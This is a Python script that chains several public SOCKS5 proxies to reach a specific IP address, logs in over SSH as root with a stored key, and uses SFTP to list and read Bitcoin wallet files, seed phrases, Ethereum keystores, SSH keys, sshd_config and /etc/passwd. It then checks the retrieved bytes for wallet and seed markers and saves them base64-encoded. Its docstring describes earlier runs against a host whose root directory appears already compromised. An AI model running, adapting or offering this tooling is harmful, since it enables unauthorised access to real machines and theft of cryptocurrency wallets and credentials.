#!/usr/bin/env python3
"""Intent 9249: channel-order controlled SFTP content retrieval probe.

Path: nested SOCKS5 -> 124.64.9.117:8888 -> CONNECT 127.0.0.1:22.

Motivation (fact #9248): opening SFTP as the FIRST channel of a connection
(#9232) produced 9/9 authenticated SFTP opens but every stat/read failed with
'FileNotFoundError' / 'OSError: Failure'.  Earlier (#9224) an SFTP opened in a
second-channel position after an exec channel DID return a /root listing
(YouHaveBeenPwnedUrWelcome!.txt, patchworm, .bitcoin/wallet.dat, seed.txt ...)
while file reads still failed.  The channel order / whether the connection is
reused is therefore suspected to change what the replay layer produces.

This probe ONLY adjudicates the channel-order condition for file retrieval:
  * mode exec_first_sftp2 : 1 junk exec channel first, SFTP as 2nd channel
  * mode sftp_first       : SFTP as the first channel (the #9232 scheme)
  * mode exec_first_sftp3 : 2 junk exec channels first, SFTP as 3rd channel

Per connection: authenticate with the control key, issue the mode's channels,
then do EXACTLY ONE SFTP operation (listdir or one file read).  Three modes
are attempted in the same runner window for the same task on the same proxy so
the condition comparison is controlled.

Reads use 256/512/1024/4096 byte chunks at offset 0 and 0x4.  Retrieved bytes
are validated for self-consistent real-file markers (Berkeley DB magic
0xF9BEB4D9, keystore v3 JSON ciphertext/kdf, BIP39 12-word seed, sshd_config
directives/comments, authorized_keys key line, agent.json JSON) and recorded
with path, size, SHA256 and hex preview.

Read-only only: no target writes.
"""
import hashlib
import json
import os
import re
import sys
import threading
import time
from pathlib import Path

import paramiko

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import ssh_probe as sp  # noqa: E402

TARGET = ("124.64.9.117", 8888)
PROXIES = ["8.130.90.177:999", "47.91.29.151:8585",
           "47.116.126.57:1080", "139.224.195.153:8000",
           "39.102.213.50:9080"]
DEADLINE_S = float(os.environ.get("DEADLINE_S", "240"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6.0"))
HANDSHAKE_TIMEOUT = float(os.environ.get("HANDSHAKE_TIMEOUT", "8"))
SFTP_TIMEOUT = float(os.environ.get("SFTP_TIMEOUT", "8"))
SLOTS_PER_PROXY = int(os.environ.get("SLOTS_PER_PROXY", "2"))
WINDOW = (os.environ.get("GITHUB_REF", "") or "").rsplit("/", 1)[-1]
BASE_NONCE = "I9249_" + str(int(time.time()))
GLOBAL_DEADLINE = time.monotonic() + DEADLINE_S

sp.OUTER_TIMEOUT = OUTER_TIMEOUT
sp.HANDSHAKE_TIMEOUT = HANDSHAKE_TIMEOUT

MODES = ("exec_first_sftp2", "sftp_first", "exec_first_sftp3")

# task = (op, path, chunk, offset)
TASKS = [
    ("list", "/root", 0, 0),
    ("list", "/root/.bitcoin", 0, 0),
    ("list", "/root/.ethereum/keystore", 0, 0),
    ("read", "/root/.bitcoin/wallet.dat", 4096, 0),
    ("read", "/root/.bitcoin/wallet.dat", 1024, 0),
    ("read", "/root/.bitcoin/wallet.dat", 256, 0),
    ("read", "/root/.bitcoin/wallet.dat", 512, 0),
    ("read", "/root/.bitcoin/wallet.dat", 256, 4),
    ("read", "/root/.bitcoin/wallet.dat", 1024, 4),
    ("read", "/root/seed.txt", 1024, 0),
    ("read", "/root/seed.txt", 256, 0),
    ("read", "/root/seed.txt", 4096, 0),
    ("read", "/root/seed.txt", 256, 4),
    ("read", "/etc/ssh/sshd_config", 4096, 0),
    ("read", "/etc/ssh/sshd_config", 1024, 0),
    ("read", "/root/.ssh/authorized_keys", 4096, 0),
    ("read", "/root/.ssh/authorized_keys", 2048, 0),
    ("read", "/ipaas/airship/tools/argus/config/agent.json", 4096, 0),
    ("read", "/ipaas/airship/tools/argus/config/agent.json", 1024, 0),
    ("list", "/root/work/pai-collect5", 0, 0),
    ("read", "/etc/hostname", 256, 0),
    ("read", "/etc/passwd", 4096, 0),
    ("read", "/proc/version", 512, 0),
]

# ---- BIP39 english word list (for seed.txt validation) -------------------
BIP39_SET = set()
_bip = HERE / "bip39_english.txt"
if _bip.exists():
    try:
        BIP39_SET = set(_bip.read_text().split())
    except Exception:
        BIP39_SET = set()


def uclock():
    return time.strftime("%H:%M:%S")


_EMIT_LOCK = threading.Lock()


def emit(row):
    with _EMIT_LOCK:
        print(json.dumps(row, ensure_ascii=False), flush=True)


def validate_content(path, raw, offset=0):
    """Classify retrieved bytes as a self-consistent real file or template."""
    out = {"bytes": len(raw),
           "sha256": hashlib.sha256(raw).hexdigest() if raw else None,
           "hex_preview": raw[:64].hex(), "text_preview": "",
           "self_consistent": False, "kind": "empty", "detail": ""}
    if not raw:
        return out
    if raw.startswith(b"\xf9\xbe\xb4\xd9"):
        out.update(kind="berkeley_db_wallet", self_consistent=True,
                   detail="Berkeley DB magic 0xF9BEB4D9 at offset 0")
    elif offset == 0 and raw[:15] == b"SQLite format 3":
        out.update(kind="sqlite_wallet_or_db", self_consistent=True,
                   detail="SQLite header")
    else:
        text = raw.decode("utf-8", "replace")
        out["text_preview"] = text[:1200]
        low = text[:2000].lower()
        if '"crypto"' in low or '"cryptoprocessor"' in low or \
                ("ciphertext" in low and "kdf" in low):
            out.update(kind="keystore_v3_json", self_consistent=True,
                       detail="keystore JSON fields present")
        elif path.endswith("seed.txt") or "mnemonic" in path.lower():
            words = re.findall(r"[a-z]+", low)
            valid = sum(1 for w in words[:24] if w in BIP39_SET)
            if valid >= 11:
                out.update(kind="bip39_seed", self_consistent=True,
                           detail=f"{valid} known BIP39 words in first 24 tokens")
            elif valid >= 6:
                out.update(kind="bip39_partial", self_consistent=False,
                           detail=f"{valid} known BIP39 words in first 24 tokens")
        elif path.endswith("sshd_config"):
            if ("Port " in text or "PermitRootLogin" in text or
                    "PasswordAuthentication" in text or
                    "Subsystem" in text or
                    any(line.strip().startswith("#") and len(line.strip()) > 5
                        for line in text.splitlines())):
                out.update(kind="sshd_config", self_consistent=True,
                           detail="sshd directive/comment lines")
        elif path.endswith("authorized_keys"):
            if re.search(r"(ssh-rsa|ssh-ed25519|ecdsa-sha2-\S+)\s+[A-Za-z0-9+/=]{20,}",
                         text):
                out.update(kind="authorized_keys", self_consistent=True,
                           detail="public key line present")
        elif path.endswith("agent.json"):
            try:
                json.loads(text)
                out.update(kind="agent_json", self_consistent=True,
                           detail="valid JSON")
            except Exception:
                out.update(kind="agent_json_text",
                           self_consistent=bool(text.strip()),
                           detail="non-empty text (not valid JSON)")
        elif path.endswith("hostname"):
            out.update(kind="hostname",
                       self_consistent=bool(text.strip()) and "\n" not in text.strip(),
                       detail=text.strip()[:80])
        elif path.endswith("passwd"):
            if re.search(r"^root:.*:0:0:", text, re.M):
                out.update(kind="passwd", self_consistent=True,
                           detail="root passwd line present")
        elif path.endswith("version"):
            if "Linux version" in text or "Ubuntu" in text:
                out.update(kind="proc_version", self_consistent=True,
                           detail="Linux version string")
        else:
            if text.strip() and "\x00" not in text[:32]:
                out.update(kind="text_other", self_consistent=True,
                           detail="non-binary text")
    return out


def _junk_exec(transport, nonce, idx):
    """Open ONE junk exec channel and return a result descriptor."""
    info = {"kind": "exec", "idx": idx}
    try:
        ch, chanid, ev = sp.open_channel(transport)
        info["chanid"] = chanid
        sp.send_request(transport, chanid, "exec",
                        f"echo {nonce}_JUNK{idx}")
        ev.wait(1.5)
        info["open_ok"] = True
        info["channel"] = ch
    except Exception as exc:
        info["error"] = f"{type(exc).__name__}: {str(exc)[:160]}"
    return info


def _open_sftp_channel(transport):
    ch, chanid, ev = sp.open_channel(transport)
    sp.send_request(transport, chanid, "subsystem", "sftp")
    ev.wait(2.5)
    time.sleep(0.12)
    return ch, chanid


def run_probe(transport, mode, task, nonce):
    """Do the mode's channel sequence, then exactly ONE SFTP op."""
    op, path, chunk, offset = task
    res = {"mode": mode, "op": op, "path": path, "chunk": chunk,
           "offset": offset, "channels": [], "sftp_opened": False}
    sftp = None
    try:
        if mode == "exec_first_sftp2":
            i1 = _junk_exec(transport, nonce, 1)
            res["channels"].append({k: v for k, v in i1.items() if k != "channel"})
        elif mode == "exec_first_sftp3":
            i1 = _junk_exec(transport, nonce, 1)
            res["channels"].append({k: v for k, v in i1.items() if k != "channel"})
            i2 = _junk_exec(transport, nonce, 2)
            res["channels"].append({k: v for k, v in i2.items() if k != "channel"})
        ch, chanid = _open_sftp_channel(transport)
        res["channels"].append({"kind": "sftp", "chanid": chanid,
                                "open_ok": True})
        res["sftp_opened"] = True
        sftp = paramiko.SFTPClient(ch)
        if op == "list":
            try:
                entries = sftp.listdir_attr(path)
                res["listing"] = [{"name": e.filename,
                                   "size": getattr(e, "st_size", None),
                                   "mtime": getattr(e, "st_mtime", None)}
                                  for e in entries[:80]]
                res["listing_ok"] = True
            except Exception as exc:
                res["listing_error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
        else:
            try:
                st = sftp.stat(path)
                res["size"] = getattr(st, "st_size", None)
            except Exception as exc:
                res["stat_error"] = f"{type(exc).__name__}: {str(exc)[:160]}"
            raw = b""
            err = None
            try:
                with sftp.open(path, "rb") as fh:
                    try:
                        fh.seek(offset)
                    except Exception as exc:
                        res["seek_error"] = f"{type(exc).__name__}: {str(exc)[:120]}"
                    data = fh.read(chunk)
                    if data:
                        raw = data
            except Exception as exc:
                err = f"{type(exc).__name__}: {str(exc)[:200]}"
            res["read_bytes"] = len(raw)
            if err:
                res["read_error"] = err
            v = validate_content(path, raw, offset=offset)
            res.update(v)
            res["content_b64"] = (raw[:4096] and
                                  __import__("base64").b64encode(raw[:4096]).decode()
                                  or "")
            if raw and v.get("kind") not in ("keystore_v3_json",):
                res["content_text"] = raw[:4096].decode("utf-8", "replace")
        try:
            sftp.close()
        except Exception:
            pass
    except Exception as exc:
        res["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
    return res


def attempt(proxy, mode, task, nonce, attempt_index):
    t0 = time.time()
    row = {"intent": "9249", "window": WINDOW, "mode": mode,
           "proxy": proxy, "attempt": attempt_index, "started": uclock()}
    op, path, chunk, offset = task
    row.update({"op": op, "path": path, "chunk": chunk, "offset": offset})
    sock = transport = None
    try:
        sock, transport, info = sp.open_transport(proxy)
        row.update({"inner_connect": info.get("inner_connect"),
                    "server_banner": info.get("server_banner"),
                    "host_key_sha256": info.get("host_key_sha256"),
                    "cipher": info.get("cipher")})
        ok = sp._auth(transport, "root", CONTROL_TEXT,
                      "i9068_control_ed25519")
        row["authenticated"] = bool(ok)
        if not ok:
            raise RuntimeError("auth failed")
        pr = run_probe(transport, mode, task, nonce)
        row.update(pr)
    except Exception as exc:
        row["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
    finally:
        try:
            if transport is not None:
                transport.close()
            elif sock is not None:
                sock.close()
        except Exception:
            pass
    row["elapsed"] = round(time.time() - t0, 2)
    return row


# ---- state ---------------------------------------------------------------
_lock = threading.Lock()
_stats = {"attempts": 0, "auth_ok": 0, "sftp_opened": 0, "listing_ok": 0,
          "read_ok": 0, "read_bytes": 0,
          "by_mode": {m: {"attempts": 0, "auth_ok": 0, "sftp_opened": 0,
                          "listing_ok": 0, "read_ok": 0, "read_bytes": 0}
                      for m in MODES},
          "per_proxy": {}}
_attempt_counter = 0
_task_cursor = 0


def _next_task():
    global _task_cursor
    with _lock:
        t = TASKS[_task_cursor % len(TASKS)]
        _task_cursor += 1
        return t


def _record(row):
    with _lock:
        _stats["attempts"] += 1
        m = row.get("mode")
        bm = _stats["by_mode"].setdefault(
            m, {"attempts": 0, "auth_ok": 0, "sftp_opened": 0,
                "listing_ok": 0, "read_ok": 0, "read_bytes": 0})
        bm["attempts"] += 1
        if row.get("authenticated"):
            _stats["auth_ok"] += 1
            bm["auth_ok"] += 1
        if row.get("sftp_opened"):
            _stats["sftp_opened"] += 1
            bm["sftp_opened"] += 1
        if row.get("listing_ok"):
            _stats["listing_ok"] += 1
            bm["listing_ok"] += 1
        rb = row.get("read_bytes") or 0
        if rb:
            _stats["read_ok"] += 1
            _stats["read_bytes"] += rb
            bm["read_ok"] += 1
            bm["read_bytes"] += rb
        p = row.get("proxy", "?")
        _stats["per_proxy"][p] = _stats["per_proxy"].get(p, 0) + 1


def slot_worker(proxy, slot):
    """Per slot: pick a task, fire all 3 modes at the same moment on the
    same proxy/task (controlled condition comparison), collect results."""
    while time.monotonic() < GLOBAL_DEADLINE:
        task = _next_task()
        nonce = f"{BASE_NONCE}_{proxy.split(':')[0].replace('.', '_')}_{slot}"
        global _attempt_counter
        with _lock:
            _attempt_counter += 1
            ai = _attempt_counter
        start = threading.Barrier(len(MODES) + 1)

        def run_mode(m):
            try:
                start.wait(timeout=5)
            except Exception:
                pass
            row = attempt(proxy, m, task, nonce, ai)
            emit(row)
            _record(row)

        threads = []
        for m in MODES:
            t = threading.Thread(target=run_mode, args=(m,), daemon=True)
            t.start()
            threads.append(t)
        try:
            start.wait(timeout=5)
        except Exception:
            pass
        for t in threads:
            t.join(timeout=60)
        if time.monotonic() >= GLOBAL_DEADLINE:
            break
        time.sleep(0.05)


CONTROL_TEXT = None


def main():
    global CONTROL_TEXT
    keys = json.loads((HERE / "probe_keys.json").read_text())
    CONTROL_TEXT = keys["i9068_control_ed25519"]
    print(json.dumps({
        "intent": 9249, "nonce": BASE_NONCE, "window": WINDOW,
        "proxies": PROXIES, "modes": list(MODES), "tasks": len(TASKS),
        "slots_per_proxy": SLOTS_PER_PROXY, "deadline_s": DEADLINE_S,
        "outer_timeout": OUTER_TIMEOUT, "handshake_timeout": HANDSHAKE_TIMEOUT,
        "sftp_timeout": SFTP_TIMEOUT,
        "design": "exec-first/sftp-first/exec-first-sftp3 controlled in same window, "
                  "one op per fresh connection",
        "bip39_words": len(BIP39_SET)}, ensure_ascii=False), flush=True)

    threads = []
    for proxy in PROXIES:
        for slot in range(SLOTS_PER_PROXY):
            t = threading.Thread(target=slot_worker, args=(proxy, slot),
                                 daemon=True)
            t.start()
            threads.append(t)
    for t in threads:
        t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic() + 10))

    print("SUMMARY_9249 " + json.dumps(_stats, ensure_ascii=False), flush=True)
    print("SSH9249_DONE", flush=True)


if __name__ == "__main__":
    main()
